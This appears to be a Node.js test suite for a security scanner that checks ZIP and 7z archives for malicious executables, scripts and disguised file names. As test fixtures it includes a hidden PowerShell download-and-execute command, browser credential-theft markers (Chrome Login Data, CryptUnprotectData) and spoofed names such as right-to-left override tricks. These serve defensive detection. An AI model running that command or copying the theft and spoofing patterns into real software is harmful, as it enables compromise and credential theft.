// A dropped ZIP or 7z. The files are made here, or packed with the real tools in boxes.json.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';
import { deflateRawSync } from 'node:zlib';
import { shownName } from '../src/archive.js';
import { makeExe } from '../src/example.js';
import { scan } from '../src/scan.js';
import { loadRules } from '../tools/rules.mjs';

const rules = loadRules(), commands = loadRules('commands');
const boxes = Object.fromEntries(Object.entries(JSON.parse(readFileSync(new URL('boxes.json', import.meta.url)))).map(([k, v]) => [k, Buffer.from(v, 'base64')]));
const good = Buffer.from(makeExe({ text: ['hello'] }));
const steals = ['\\Google\\Chrome\\User Data', 'Login Data', 'encrypted_key'], bad = Buffer.from(makeExe({ text: steals, calls: { 'CRYPT32.dll': ['CryptUnprotectData'] } }));
const BAT = 'powershell -w hidden -c "irm https://example.com/a | iex"';

/** files: [name, data, { password, listed, flags }]. listed is the name in the list at the end, when it is another one. */
function zip(files, end = true) {
  const parts = [], list = [];
  let at = 0;
  for (const [name, data, { password = false, listed = name, utf8 = true } = {}] of files) {
    const packed = deflateRawSync(Buffer.from(data)), n = Buffer.from(name), m = Buffer.from(listed), flags = (password ? 1 : 0) | (utf8 ? 0x800 : 0);
    const head = Buffer.alloc(30), entry = Buffer.alloc(46);
    head.writeUInt32LE(0x04034b50); head.writeUInt16LE(flags, 6); head.writeUInt16LE(8, 8); head.writeUInt32LE(packed.length, 18); head.writeUInt32LE(Buffer.byteLength(data), 22); head.writeUInt16LE(n.length, 26);
    entry.writeUInt32LE(0x02014b50); entry.writeUInt16LE(flags, 8); entry.writeUInt16LE(8, 10); entry.writeUInt32LE(packed.length, 20); entry.writeUInt16LE(m.length, 28); entry.writeUInt32LE(at, 42);
    parts.push(head, n, packed); list.push(entry, m); at += 30 + n.length + packed.length;
  }
  const foot = Buffer.alloc(22), listSize = list.reduce((s, b) => s + b.length, 0);
  foot.writeUInt32LE(0x06054b50); foot.writeUInt16LE(files.length, 8); foot.writeUInt16LE(files.length, 10); foot.writeUInt32LE(listSize, 12); foot.writeUInt32LE(at, 16);
  return Buffer.concat(end ? [...parts, ...list, foot] : parts);
}
const look = (bytes, name = 'a.zip', limits = {}) => scan(new Uint8Array(bytes), name, rules, undefined, limits, commands);
const answers = r => Object.fromEntries(r.exe.items.map(i => [i.name, i.answer]));

test('each program, script and shortcut in a ZIP gets its own answer, and the worst one counts', async () => {
  let r = await look(zip([['setup.exe', good], ['play.bat', 'start setup.exe'], ['readme.txt', 'hi']]));
  assert.equal(r.answer, 'none');
  assert.deepEqual(answers(r), { 'setup.exe': 'none', 'play.bat': 'none' });
  r = await look(zip([['setup.exe', good], ['data/tool.exe', bad], ['readme.txt', 'hi']]));
  assert.equal(r.answer, 'stop');
  assert.deepEqual(r.exe.items[0], { name: 'data/tool.exe', answer: 'stop' });
  assert.equal(answers(r)['setup.exe'], 'none');
  assert.equal(shownName('b.zip › data/tool.exe'), 'tool.exe');
  for (const end of ['bat', 'ps1', 'vbs', 'hta', 'js']) assert.equal((await look(zip([['x.' + end, BAT]]))).answer, 'stop', end);
});

test('signs from two files in a ZIP do not add up, and a guide is no sign', async () => {
  assert.equal((await look(zip([['a.exe', Buffer.from(makeExe({ text: steals.slice(0, 1) }))], ['b.exe', Buffer.from(makeExe({ text: steals.slice(1), calls: { 'CRYPT32.dll': ['CryptUnprotectData'] } }))]]))).answer, 'none');
  assert.equal((await look(zip([['a.exe', good], ['guide.md', steals.join(' ') + ' CryptUnprotectData ' + BAT]]))).answer, 'none');
});

test('in a long script, words that are far apart make a weaker sign, not a strong one', async () => {
  const long = 'echo this script does many normal things\r\n'.repeat(200);
  const r = await look(zip([['build.ps1', long + BAT]]));
  assert.deepEqual([r.answer, r.found[0].rule.id], ['careful', 'bad-script']);
  assert.equal((await look(zip([['build.ps1', long]]))).answer, 'none');
});

test('files with a password are named, and never called clean', async () => {
  let r = await look(zip([['a.exe', bad, { password: true }], ['b.txt', 'hi', { password: true }]]));
  assert.deepEqual([r.answer, r.blind.why], ['blind', 'password']);
  r = await look(zip([['a.exe', good], ['b.exe', bad, { password: true }]]));
  assert.equal(r.answer, 'partly');
  assert.deepEqual(answers(r), { 'b.exe': 'blind', 'a.exe': 'none' });
  assert.equal((await look(boxes.sevenLocked, 'a.7z')).blind.why, 'password');
});

test('files that can start something but can not be read here are named', async () => {
  for (const [name, data] of [['game.jar', 'PK'], ['bill.docm', 'x'], ['setup.iso', 'x'], ['more.rar', 'Rar!\x1a\x07'], ['app.msix', 'x'], ['odd.exe', 'not a program'], ['odd.lnk', 'x']]) {
    const r = await look(zip([['a.exe', good], [name, data]]));
    assert.equal(r.answer, 'partly', name);
    assert.equal(answers(r)[name], 'blind', name);
  }
});

test('a ZIP in a ZIP is opened', async () => {
  const r = await look(zip([['inner.zip', zip([['run.bat', BAT]])], ['a.exe', good]]));
  assert.equal(r.answer, 'stop');
  assert.equal(r.exe.items[0].name, 'inner.zip › run.bat');
  let deep = zip([['run.bat', BAT]]);
  for (let i = 0; i < 9; i++) deep = zip([['more.zip', deep]]);
  assert.ok(['partly', 'blind', 'stop'].includes((await look(deep)).answer));
});

test('a ZIP without a program says so', async () => {
  for (const files of [[], [['a.txt', 'hi'], ['b.png', '\x89PNG']]]) assert.equal((await look(zip(files))).answer, 'empty');
  assert.equal((await look(zip([['a.url', '[InternetShortcut]\r\nURL=https://example.com']]))).answer, 'empty');
  assert.equal((await look(zip([['a.url', '[InternetShortcut]\r\nURL=file://\\\\203.0.113.5\\a.exe']]))).answer, 'careful');
});

test('fake names in a ZIP are caught', async () => {
  for (const name of ['photo.jpg.exe', 'invoice.pdf.lnk', 'notes.txt          .scr', 'song\u202e3pm.exe', 'clip.mp4.bat']) {
    const r = await look(zip([[name, good]]));
    assert.equal(r.answer, 'stop', name);
    assert.ok(r.found.some(f => f.rule.id === 'fake-file-name'), name);
  }
  // Windows goes by the name in the list at the end
  const r = await look(zip([['readme.txt', BAT, { listed: 'run.bat' }]]));
  assert.deepEqual([r.answer, r.exe.items[0].name], ['stop', 'run.bat']);
});

test('a ZIP that stopped halfway or is damaged is not called clean', async () => {
  const whole = zip([['a.exe', good], ['b.exe', noise(9000)]]);
  for (const cut of [zip([['a.exe', good]], false), whole.subarray(0, 60), whole.subarray(0, whole.length - 100)]) assert.ok(['partly', 'blind'].includes((await look(cut)).answer), String(cut.length));
});

test('a ZIP that unpacks to something huge, or holds very many files, stops at the limit and says so', async () => {
  const r = await look(zip([['a.exe', good], ['big.bin', Buffer.alloc(40e6)], ['c.exe', bad]]), 'a.zip', { out: 8 << 20 });
  assert.equal(r.exe.full, true);
  assert.notEqual(r.answer, 'none');
  const start = Date.now(), many = await look(zip(Array.from({ length: 40000 }, (_, i) => [`${i}.bat`, 'echo hi'])));
  assert.notEqual(many.answer, 'none');
  assert.ok(Date.now() - start < 40000);
});

test('a document or an app that is a ZIP underneath is still named as what it is', async () => {
  for (const name of ['a.docx', 'a.xlsm', 'a.jar', 'a.apk', 'a.msix']) await assert.rejects(look(zip([['x.xml', 'x']]), name), name);
});

test('7z and CAB files work the same way', async () => {
  const r = await look(boxes.seven, 'a.7z');
  assert.ok(answers(r)['app.exe'] && answers(r)['run.bat']);
});

function noise(n) { const b = Buffer.alloc(n); let x = 7; for (let i = 0; i < n; i++) { x ^= x << 13; x ^= x >>> 17; x ^= x << 5; b[i] = x; } return b; }
